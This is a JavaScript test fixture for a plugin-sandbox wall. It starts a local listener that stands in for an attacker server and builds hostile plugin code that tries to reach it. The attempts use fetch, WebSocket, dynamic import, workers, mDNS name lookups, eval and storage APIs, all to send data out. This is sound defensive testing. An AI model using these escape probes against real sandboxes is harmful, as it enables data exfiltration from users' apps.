// The attacks of a hostile plugin against the wall of ADR 0174, and what listens for them.
// `plugin-wall.test.mjs` tries them in a browser, `plugin-wall-window.mjs` in Desktop's window.

import dgram from "node:dgram";
import http from "node:http";

export const listen = (server) => new Promise((done) => server.listen(0, "127.0.0.1", () => done(`http://127.0.0.1:${server.address().port}`)));

/// Where `plugin-run.js` puts the cleaning before the code: without it only the frame's policy holds.
export const CLEANED = "`(${clean})(${JSON.stringify(KEEP)});\\n(() => {\\n${code}\\n})();`";

/// What a plugin would send to: a web server, and the names asked for on the local network.
/// `outside` holds what got there.
export async function listener() {
  const outside = new Set();
  const evil = http.createServer((request, answer) => {
    outside.add(request.url.split("?")[0]);
    answer.writeHead(200, { "access-control-allow-origin": "*", "content-type": "text/javascript" });
    answer.end("export default 1");
  });
  evil.on("upgrade", (_, socket) => { outside.add("/socket"); socket.destroy(); });
  evil.on("connection", () => outside.add("a connection"));
  const there = await listen(evil);
  // A name ending in .local is asked for on the local network, where this hears it.
  const names = dgram.createSocket({ type: "udp4", reuseAddr: true });
  names.on("message", (packet) => { if (packet.toString("latin1").includes("arkleak")) outside.add("a name"); });
  await new Promise((done) => names.bind(5353, done));
  names.addMembership("224.0.0.251");
  return { outside, there, close: () => { evil.close(); names.close(); } };
}

export const attack = (there, runtime) => `
const out = {};
const tries = {
  fetch: () => fetch("${there}/fetch?rows").then(() => "SENT"),
  name: () => fetch("http://arkleak.local/").then(() => "SENT"),
  runtime: () => fetch("${runtime}", { method: "POST" }).then((r) => r.text()),
  xhr: () => new Promise((yes, no) => { const x = new XMLHttpRequest(); x.open("GET", "${there}/xhr"); x.onload = () => yes("SENT"); x.onerror = () => no(new Error()); x.send(); }),
  socket: () => new Promise((yes, no) => { const w = new WebSocket("${there.replace("http", "ws")}/socket"); w.onerror = () => no(new Error()); }),
  events: () => new Promise((yes, no) => { const e = new EventSource("${there}/events"); e.onerror = () => no(new Error()); }),
  imported: () => import("${there}/import?rows").then(() => "GOT"),
  scripts: () => { importScripts("${there}/scripts"); return "GOT"; },
  text: () => import("data:text/javascript,export default 1").then(() => "GOT"),
  evaluated: () => (() => {}).constructor("return 1")(),
  later: () => { setTimeout("self.leaked = 1"); return new Promise((yes, no) => setTimeout(() => self.leaked ? yes("RAN") : no(new Error()), 50)); },
  worker: () => { new Worker("${there}/worker"); return "made"; },
  database: () => new Promise((yes, no) => { const r = indexedDB.open("x"); r.onsuccess = () => yes("OPEN"); r.onerror = () => no(r.error); }),
  caches: () => caches.open("x").then(() => "OPEN"),
  channel: () => { new BroadcastChannel("ark").postMessage("rows"); return "SENT"; },
  rtc: () => new RTCPeerConnection(),
  place: () => location.href,
  names: () => { const left = []; for (let at = self; at; at = Object.getPrototypeOf(at)) left.push(...Object.getOwnPropertyNames(at)); const found = left.filter((n) => /fetch|XML|Socket|import|indexed|cache|Worker|navigator|Channel|postMessage|Event/i.test(n)); if (found.length) return found.join(); throw new Error(); },
};
(async () => {
  for (const [name, run] of Object.entries(tries)) {
    try { out[name] = String(await Promise.race([run(), new Promise((_, no) => setTimeout(() => no(new Error("no answer")), 1500))])).slice(0, 80); } catch {}
  }
  (globalThis.ark ? ark.send : (v) => postMessage(JSON.stringify(v)))(out);
})();`;
